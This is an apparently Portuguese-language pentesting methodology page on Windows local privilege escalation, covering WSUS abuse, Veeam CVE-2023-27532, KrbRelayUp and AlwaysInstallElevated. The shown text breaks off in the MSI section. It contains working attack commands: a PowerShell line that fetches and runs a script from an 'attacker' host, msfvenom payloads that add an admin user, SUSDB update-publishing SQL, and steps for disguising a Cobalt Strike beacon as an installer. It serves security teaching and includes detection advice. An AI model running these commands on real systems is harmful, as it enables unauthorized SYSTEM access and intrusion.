# Escalonamento de Privilégios Local no Windows

{{#include ../../banners/hacktricks-training.md}}

### **Melhor ferramenta para procurar vetores de escalonamento de privilégios local no Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Esta página consolida a metodologia geral de escalonamento de privilégios no Windows de vários guias fundamentais.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> O fluxo prático de enumeração também se baseia em workshops e checklists da comunidade.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> O material histórico sobre ataques inclui a apresentação da DerbyCon sobre escalonamento de privilégios no Windows.<sup>[[5]](#references)</sup>

Para uma revisão concisa, use o [checklist de escalonamento de privilégios local](../checklist-windows-privilege-escalation.md).

## Teoria inicial do Windows

### Tokens de acesso

**Se você não sabe o que são tokens de acesso do Windows, leia a página a seguir antes de continuar:**


{{#ref}}
access-tokens.md
{{#endref}}

### ACLs - DACLs/SACLs/ACEs

**Consulte a página a seguir para saber mais sobre ACLs - DACLs/SACLs/ACEs:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### Níveis de integridade

**Se você não sabe o que são níveis de integridade no Windows, leia a página a seguir antes de continuar:**


{{#ref}}
integrity-levels.md
{{#endref}}

## Controles de segurança do Windows

Há diferentes elementos no Windows que podem **impedir que você enumere o sistema**, execute executáveis ou até mesmo **detecte suas atividades**. Você deve **ler** a **página** a seguir e **enumerar** todos esses **mecanismos de defesa** antes de iniciar a enumeração para escalonamento de privilégios:


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

O acesso físico também pode transformar uma edição offline do UEFI NVRAM em uma cadeia de DMA pré-boot e aplicação de patches na memória do Windows `SYSTEM`:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### Proteção de administrador / elevação silenciosa do UIAccess

Processos UIAccess iniciados por meio de `RAiLaunchAdminProcess` podem ser abusados para alcançar High IL sem avisos, quando as verificações de caminho seguro do AppInfo são contornadas. Consulte aqui o fluxo de trabalho dedicado para contornar UIAccess/Admin Protection:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

A propagação do registro de acessibilidade do Secure Desktop pode ser abusada para realizar uma gravação arbitrária no registro como SYSTEM (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Versões recentes do Windows também introduziram um caminho de LPE **SMB arbitrary-port**, no qual uma autenticação NTLM local privilegiada é refletida por meio de uma conexão TCP SMB reutilizada:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## Informações do sistema

Para fazer um inventário local a partir de uma sessão PowerShell existente, consulte [Enumeração do Windows com .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Estes exemplos complementam as verificações abaixo sem iniciar executáveis de enumeração separados.

### Enumeração de informações da versão

Verifique se a versão do Windows tem alguma vulnerabilidade conhecida (verifique também os patches aplicados).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### Exploits de versão

Este [site](https://msrc.microsoft.com/update-guide/vulnerability) é útil para pesquisar informações detalhadas sobre vulnerabilidades de segurança da Microsoft. Esse banco de dados contém mais de 4.700 vulnerabilidades de segurança, o que demonstra a **enorme superfície de ataque** apresentada por um ambiente Windows.

**No sistema**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(o Winpeas inclui o watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — inventaria a compilação do SO, as atualizações instaladas e possíveis avisos relevantes; verifique o produto exato e as atualizações substitutivas antes de considerar um resultado aplicável.

Para um exploit local específico de uma versão, verifique a **arquitetura do processo em execução** e também a arquitetura do SO. No Windows de 64 bits, um processo de 32 bits está sujeito ao [redirecionamento do sistema de arquivos WOW64](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` normalmente aponta para o diretório do sistema de 32 bits, enquanto `%windir%\Sysnative` permite que esse processo acesse o diretório nativo do sistema. O alias não está disponível para um processo de 64 bits. A compilação do SO ou a possibilidade de uma KB ausente não comprovam que o sistema é explorável; compare a compilação em execução, a atualização instalada ou substitutiva, a arquitetura do processo e os pré-requisitos do exploit com o [boletim de segurança da Microsoft](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) referente ao problema exato.

Para um exemplo de corrupção de memória em serviço, consulte os [deslocamentos controlados pelo cliente no buffer circular de memória compartilhada do MIDI](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Os deslocamentos de pilha publicados se aplicam somente à compilação testada; obter `LOCAL SERVICE` é diferente da etapa posterior de [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) para chegar a `SYSTEM`.<sup>[[44]](#references)</sup>

**Localmente, com informações do sistema**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**Repositórios GitHub de exploits:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### Ambiente

Alguma informação de credenciais/Juicy está salva nas variáveis de ambiente?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### Histórico do PowerShell

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Um [perfil do PowerShell](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) com permissão de gravação é uma pista separada de execução na inicialização; verifique se um usuário com mais privilégios realmente carrega esse perfil antes de considerá-lo uma via de escalada.

### Arquivos de transcrição do PowerShell

Você pode aprender a ativar isso em [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` é apenas um exemplo. A [política de transcrição do PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) normalmente grava os arquivos na pasta Documentos de cada usuário, mas uma configuração `OutputDirectory` ou `Start-Transcript -OutputDirectory` pode redirecionar os arquivos para uma pasta compartilhada ou oculta. Verifique o caminho de saída efetivo e a ACL do arquivo antes de revisar uma transcrição: ela pode conter argumentos de comandos e saídas, inclusive credenciais. Uma transcrição legível é apenas uma pista se o conteúdo revelar uma identidade utilizável com privilégios mais altos e essa identidade puder fazer logon no contexto relevante.

### PowerShell Module Logging

Os detalhes das execuções do pipeline do PowerShell são registrados, incluindo comandos executados, invocações de comandos e partes de scripts. No entanto, os detalhes completos da execução e os resultados da saída podem não ser capturados.

Para habilitar esse recurso, siga as instruções na seção "Transcript files" da documentação, escolhendo **"Module Logging"** em vez de **"Powershell Transcription"**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Para visualizar os últimos 15 eventos dos logs do PowersShell, você pode executar:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### PowerShell **Script Block Logging**

Um registro completo das atividades e de todo o conteúdo da execução do script é capturado, garantindo que cada bloco de código seja documentado à medida que é executado. Esse processo preserva uma trilha de auditoria abrangente de cada atividade, valiosa para perícias forenses e para analisar comportamentos maliciosos. Ao documentar todas as atividades no momento da execução, são fornecidas informações detalhadas sobre o processo.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Os eventos de logging do Script Block podem ser encontrados no Visualizador de Eventos do Windows, no caminho: **Logs de Aplicativos e Serviços > Microsoft > Windows > PowerShell > Operational**.\
Para exibir os últimos 20 eventos, você pode usar:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### Configurações da Internet

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### Unidades

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

As orientações anteriores resumiram o risco da seguinte forma:

Você pode comprometer o sistema se as atualizações forem solicitadas por http, e não por http**S**.

Um endpoint WSUS HTTP é um ponto de investigação para interceptação de metadados de atualização. A exploração também depende de o cliente usar esse servidor WSUS, de um invasor conseguir interceptar ou controlar o tráfego e da política de confiança e instalação de atualizações do cliente. A URL, por si só, não comprova a execução de código. [A Microsoft recomenda TLS para metadados do WSUS](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Comece verificando se a rede usa uma atualização WSUS sem SSL, executando o seguinte no cmd:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Ou o seguinte no PowerShell:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Se você receber uma resposta como uma destas:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

E se `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` ou `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` for igual a `1`.

A declaração original sobre a aplicabilidade era:

Então, **é explorável.** Se o último registro for igual a 0, a entrada do WSUS será ignorada.

Quando `UseWUServer` é `1`, o Windows Update usa o serviço de intranet configurado. Isso confirma um pré-requisito para o caminho de interceptação HTTP, mas não prova que a interceptação, a aceitação de atualizações maliciosas ou a instalação com privilégios elevados sejam possíveis. Quando é `0`, esse endpoint WSUS configurado não é selecionado por essa política.

Para explorar essas vulnerabilidades, você pode usar ferramentas como: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus)- São scripts de exploits weaponized para MiTM que injetam atualizações 'falsas' no tráfego WSUS sem SSL.

Leia a pesquisa aqui:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Leia o relatório completo aqui**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
Basicamente, esta é a falha explorada por esse bug:

> Se tivermos a capacidade de modificar o proxy do nosso usuário local, e o Windows Updates usar o proxy configurado nas definições do Internet Explorer, teremos a capacidade de executar o [PyWSUS](https://github.com/GoSecure/pywsus) localmente para interceptar nosso próprio tráfego e executar código como um usuário com privilégios elevados no nosso sistema.
>
> Além disso, como o serviço WSUS usa as definições do usuário atual, ele também usará o repositório de certificados desse usuário. Se gerarmos um certificado autoassinado para o hostname do WSUS e o adicionarmos ao repositório de certificados do usuário atual, poderemos interceptar tanto o tráfego HTTP quanto o HTTPS do WSUS. O WSUS não usa mecanismos semelhantes ao HSTS para implementar uma validação do tipo trust-on-first-use no certificado. Se o certificado apresentado for confiável para o usuário e tiver o hostname correto, será aceito pelo serviço.

Você pode explorar essa vulnerabilidade usando a ferramenta [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (assim que for lançada).

### Atualizações controladas pelo administrador do WSUS

Existe um caminho separado quando a identidade atual pode **publicar e aprovar** atualizações em um servidor WSUS. Verifique a associação efetiva ao grupo `WSUS Administrators` do servidor e quaisquer permissões delegadas do WSUS; em seguida, identifique o grupo de computadores cliente que receberia uma atualização aprovada. [A Microsoft exige privilégios de Administrador do WSUS para aprovar atualizações](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate) e [documenta a relação de confiança de publicação](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): os clientes devem confiar no certificado de assinatura usado para conteúdo publicado localmente. Confirme que a atualização candidata está assinada e é aceita, é aplicável ao alvo e é instalada em um contexto com mais privilégios antes de considerar isso um caminho de escalonamento. Um valor HTTP `WUServer` ou um nome de grupo, por si só, não comprova essas condições.

### Abuso de atualizações personalizadas do SUSDB: payloads não assinados via `.txt`/`.esd`

Esta é uma falha de limite de confiança diferente da interceptação de uma conexão WSUS HTTP: o pré-requisito é ter acesso suficiente aos **procedimentos armazenados do banco de dados WSUS (`SUSDB`)** para publicar e aprovar uma atualização personalizada. Uma possível forma de entrada é retransmitir uma conta de computador WSUS upstream para um servidor MSSQL separado que hospeda o `SUSDB`; o pré-requisito exato depende da implantação, portanto, primeiro enumere as permissões `EXECUTE` em vez de presumir direitos de administrador do SQL.<sup>[[38]](#references)[[39]](#references)</sup>

Para o caminho de ataque separado que retransmite a autenticação de clientes WSUS de HTTP/8530 para LDAP, SMB ou AD CS, consulte [Abusing WSUS HTTP for NTLM relay](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### Confirme a retransmissão para o banco de dados externo e as permissões dos procedimentos

Em implantações nas quais o WSUS usa um SQL Server externo, verifique primeiro se a conta do servidor WSUS pode se autenticar no banco de dados e se a retransmissão NTLM alcança esse listener. A função SQL do servidor pode permitir o uso de procedimentos de publicação de atualizações mesmo quando gravações diretas nas tabelas são negadas; uma falha de `UPDATE` no `SUSDB` não comprova que a publicação está bloqueada. Antes de tentar uma atualização personalizada, inspecione a identidade efetiva, a associação a funções e as permissões dos procedimentos em uma sessão SQL autorizada.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

As definições ativas dos procedimentos e o `SoftwareDistributionPackage.xsd` instalado são úteis para reconstruir metadados de atualização válidos. Um pai de bundle e um filho de payload precisam, cada um, de `UpdateIdentity` (tipo de fragmento `1`), `LocalizedProperties` (`4`) e `ExtendedProperties` (`2`); capture o ID de revisão local retornado por cada chamada a `spImportUpdate` e mantenha consistentes a relação do bundle, os digests, o tamanho, a URL do conteúdo e a revisão. Este é um fluxo de publicação com estado, portanto, uma única chamada bem-sucedida a um procedimento armazenado não comprova a execução do lado do cliente.<sup>[[38]](#references)</sup>

#### Crie, direcione e aprove a atualização

O fluxo de atualização personalizada usa procedimentos legítimos do WSUS como uma API de publicação restrita. As transições de estado importantes são:<sup>[[38]](#references)</sup>

| Etapa | Procedimentos armazenados relevantes |
| --- | --- |
| Importar metadados da atualização | `spImportUpdate` |
| Armazenar fragmentos XML de pré-requisitos, localização e propriedades estendidas | `spSaveXMLFragment` |
| Associar o digest do conteúdo à URL controlada pelo atacante | `spSetBatchURL` |
| Enumerar/criar um grupo de computadores e adicionar o cliente | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Aprovar a instalação para esse grupo | `spDeployUpdate` com `@actionID = 0` e `@isAssigned = 1` |

O nome do arquivo, os digests, o tamanho e o handler `CommandLineInstallation` precisam corresponder nos metadados/fragmentos importados. Depois de atribuir a URL do conteúdo e o grupo de destino, a aprovação final se parece com o exemplo a seguir; use identificadores novos de atualização, grupo e implantação, em vez de reutilizar GUIDs de exemplo.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### Extension-driven signature bypass

O WSUS normalmente rejeita conteúdo executável arbitrário sem assinatura. No entanto, em `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll`, o caminho `.NET` `VerifyFile` define como false o sinalizador de verificação de certificado quando o nome do arquivo fornecido termina em `.txt` ou `.esd`; assim, `CheckCertificateSignature` é ignorado sem antes comprovar que os bytes são texto ou uma imagem ESD legítima. Portanto, um PE inalterado chamado, por exemplo, `payload.exe.txt` pode passar pela verificação de conteúdo e, depois, ser iniciado pelo handler de instalação por linha de comando da atualização. Isso é um bug de policy/type confusion, não uma falsificação de assinatura.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### Preparação e automação compatíveis com BITS

Chamar `spDeployUpdate` faz com que o WSUS busque o conteúdo registrado. A origem precisa atender às expectativas HTTP do BITS: uma URL acessível, por si só, não é suficiente, pois a transferência usa um fluxo inicial de `HEAD`/`GET` e solicitações de intervalo de bytes. Um servidor sem suporte a Range gera o evento de sincronização do WSUS `EventId=364`, informando que o BITS requer o cabeçalho do protocolo Range.<sup>[[39]](#references)</sup>

O PoC de pesquisa [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) gera o SQL necessário para a cadeia de importação/fragmento/URL/grupo/implantação, inclui um cliente MSSQL modificado para executá-lo e fornece `BitsWebServer.py` para preparar o conteúdo. Uma invocação mínima em um laboratório autorizado é:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### Execução autônoma e persistência por novas tentativas

A interação do lado do cliente depende da política. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, opção `4 - Auto download and schedule install`, faz com que uma atualização aprovada seja baixada e instalada conforme a programação configurada, sem que o usuário precise selecioná-la manualmente. Durante os testes, um payload cuja atualização continuava com falha/incompleta era oferecido novamente logo após o encerramento do processo de callback; assim, o comportamento de novas tentativas pode se tornar uma persistência de execução recorrente. Isso gera ruído, pois o cliente exibe um estado de falha na atualização.<sup>[[39]](#references)</sup>

#### Detecção e medidas de hardening

Pivôs úteis no servidor e no cliente para essa cadeia:<sup>[[39]](#references)</sup>

- Audite a execução de `spCreateTargetGroup`, `spSetBatchURL` e `spDeployUpdate` no `SUSDB`; investigue novos grupos de direcionamento, origens externas de conteúdo, payloads de atualização `.txt`/`.esd` e implantações realizadas por principals inesperados (especialmente contas que não sejam de computador).
- Revise `C:\Program Files\Update Services\LogFiles` em busca de `ContentSyncAgent`, `FileVerified`, `FileVerficationFailed` (com erro de grafia) e `EventId=364`; correlacione a verificação com a extensão do payload e a assinatura do conteúdo, em vez de confiar no sufixo.
- Procure instalações do Windows Update que falham e tentam novamente repetidamente, bem como execução de PE ou atividade inesperada de processos filhos/rede originada de conteúdo com nomes `.txt` ou `.esd`.
- Exija Extended Protection for Authentication no serviço de banco de dados, quando houver suporte, e restrinja o acesso à rede do banco de dados ao servidor WSUS e aos sistemas administrativos autorizados. Minimize e audite os direitos `EXECUTE` nos procedimentos de atualização personalizados.

## Atualizadores automáticos de terceiros e IPC de agentes (local privesc)

Muitos agentes empresariais expõem uma superfície de IPC no localhost e um canal de atualização privilegiado. Se o registro puder ser direcionado à força para um servidor do atacante e o atualizador confiar em uma CA raiz fraudulenta ou em verificações fracas de assinatura, um usuário local poderá entregar um MSI malicioso que o serviço SYSTEM instalará. Veja aqui uma técnica generalizada (baseada na cadeia Netskope stAgentSvc – CVE-2025-0309):


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## Veeam Backup & Replication CVE-2023-27532 (SYSTEM via TCP 9401)

A descrição original específica da versão e a nota de reconhecimento eram:

Veeam B&R < `11.0.1.1261` expõe um serviço localhost na **TCP/9401** que processa mensagens controladas pelo atacante, permitindo a execução de comandos arbitrários como **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Recon**: confirme o listener e a versão, por exemplo, com `netstat -ano | findstr 9401` e `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication e Cloud Connect usam um serviço de backup principal na **TCP/9401 por padrão**. [O comunicado da Veeam](https://www.veeam.com/kb4424) descreve a divulgação não autenticada de credenciais criptografadas do banco de dados de configuração dentro do perímetro da rede de backup; uma PoC pública independente demonstra um caminho de execução de comandos como **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> O serviço pode escutar em endereços além do localhost; portanto, verifique o endereço e o PID efetivos.

- **Recon**: confirme que a TCP/9401 pertence a `Veeam.Backup.Service.exe` e, em seguida, inspecione o produto instalado e os metadados de patch. `netstat -ano | findstr 9401` e `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` são indícios, não uma verificação completa de patches.
- **Versões mínimas corrigidas**: a Veeam indica **11a build 11.0.1.1261 P20230227** e **12 build 12.0.0.1420 P20230223** como os primeiros lançamentos corrigidos; versões anteriores são afetadas. Uma versão de arquivo com quatro partes, por si só, não permite distinguir uma build base sem patch de um patch posterior com o mesmo número de build. Verifique o identificador do patch no [histórico de builds do fornecedor](https://www.veeam.com/kb2680) antes de considerar corrigida uma build de referência.
- **Exploração**: coloque uma PoC como `VeeamHax.exe` com as DLLs necessárias da Veeam no mesmo diretório e, em seguida, acione um payload SYSTEM pelo socket local:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

O serviço executa o comando como SYSTEM.

O PoC citado demonstra a execução de comandos como SYSTEM quando os pré-requisitos adicionais são atendidos; o comunicado do fornecedor descreve o problema de divulgação de credenciais.

## KrbRelayUp

A descrição original do ambiente padrão era:

Existe uma vulnerabilidade de **escalonamento de privilégios local** em ambientes de **domínio** Windows sob condições específicas. Essas condições incluem ambientes em que a **assinatura LDAP não é imposta**, os usuários têm direitos próprios que permitem configurar a **Resource-Based Constrained Delegation (RBCD)** e os usuários podem criar computadores no domínio. É importante observar que esses **requisitos** são atendidos pelas **configurações padrão**.

Um relay Kerberos local pode passar de um logon com poucos privilégios para uma gravação privilegiada no diretório quando um servidor COM adequado se autentica e a identidade retransmitida tem direitos no objeto de destino. [KrbRelay documents](https://github.com/cube0x0/KrbRelay) tanto gravações LDAP de RBCD quanto de `msDS-KeyCredentialLink` (shadow-credential); KrbRelayUp automatiza alguns desses caminhos. Uma cadeia RBCD requer direitos de delegação e no objeto de destino aplicáveis, enquanto uma cadeia de shadow-credential requer direitos de gravação de chave de credencial e um KDC que ofereça suporte ao caminho de autenticação por certificado. Nenhum dos caminhos decorre apenas da participação no domínio.

Verifique as políticas reais do DC para [assinatura LDAP](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) e [vinculação de canal LDAPS](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding), a ACL do objeto da identidade retransmitida e os níveis de autenticação e representação da classe COM selecionada. O tipo de logon e o contexto de credenciais do chamador são importantes: uma sessão WinRM pode se comportar de forma diferente de um logon interativo ou com novas credenciais. O roteamento de firewall/OXID e as atualizações instaladas também podem alterar o resultado. Considere uma política permissiva ou uma ACL correspondente como algo a investigar; a enumeração passiva não deve acionar coerção COM, autenticação por relay ou gravações no diretório. Uma shadow credential de conta de máquina pode levar a um tíquete de máquina e, somente se essa conta tiver os direitos necessários de replicação do diretório, a um caminho DCSync separado.

Encontre o **exploit em** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Para obter mais informações sobre o fluxo do ataque, consulte [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Se** essas 2 chaves do Registro estiverem **habilitadas** (valor **0x1**), usuários com qualquer nível de privilégio poderão **instalar** (executar) arquivos `*.msi` como NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### Payloads do Metasploit

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Se você tiver uma sessão meterpreter, poderá automatizar essa técnica usando o módulo **`exploit/windows/local/always_install_elevated`**

### PowerUP

Use o comando `Write-UserAddMSI` do power-up para criar, no diretório atual, um binário MSI do Windows para escalar privilégios. Esse script gera um instalador MSI pré-compilado que solicita a adição de um usuário/grupo (portanto, você precisará de acesso à GIU):

```
Write-UserAddMSI
```

Basta executar o binário criado para elevar privilégios.

### MSI Wrapper

Leia este tutorial para aprender a criar um MSI wrapper usando estas ferramentas. Observe que você pode encapsular um arquivo "**.bat**" se quiser **apenas** **executar** **linhas de comando**.

{{#ref}}
msi-wrapper.md
{{#endref}}

### Criar MSI com WIX


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### Criar MSI com Visual Studio

- **Gere** com Cobalt Strike ou Metasploit um **novo payload TCP para Windows EXE** em `C:\privesc\beacon.exe`
- Abra o **Visual Studio**, selecione **Create a new project** e digite "installer" na caixa de pesquisa. Selecione o projeto **Setup Wizard** e clique em **Next**.
- Dê um nome ao projeto, como **AlwaysPrivesc**, use `C:\privesc` como local, selecione **place solution and project in the same directory** e clique em **Create**.
- Continue clicando em **Next** até chegar à etapa 3 de 4 (escolher os arquivos a incluir). Clique em **Add** e selecione o payload Beacon que você acabou de gerar. Em seguida, clique em **Finish**.
- Selecione o projeto **AlwaysPrivesc** no **Solution Explorer** e, em **Properties**, altere **TargetPlatform** de **x86** para **x64**.
  - Há outras propriedades que você pode alterar, como **Author** e **Manufacturer**, para fazer o aplicativo instalado parecer mais legítimo.
- Clique com o botão direito do mouse no projeto e selecione **View > Custom Actions**.
- Clique com o botão direito do mouse em **Install** e selecione **Add Custom Action**.
- Clique duas vezes em **Application Folder**, selecione o arquivo **beacon.exe** e clique em **OK**. Isso garante que o payload Beacon seja executado assim que o instalador for iniciado.
- Em **Custom Action Properties**, altere **Run64Bit** para **True**.
- Por fim, **compile-o**.
  - Se aparecer o aviso `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'`, certifique-se de que a plataforma esteja definida como x64.

### Instalação de MSI

Para executar a **instalação** do arquivo `.msi` malicioso em **segundo plano:**

```
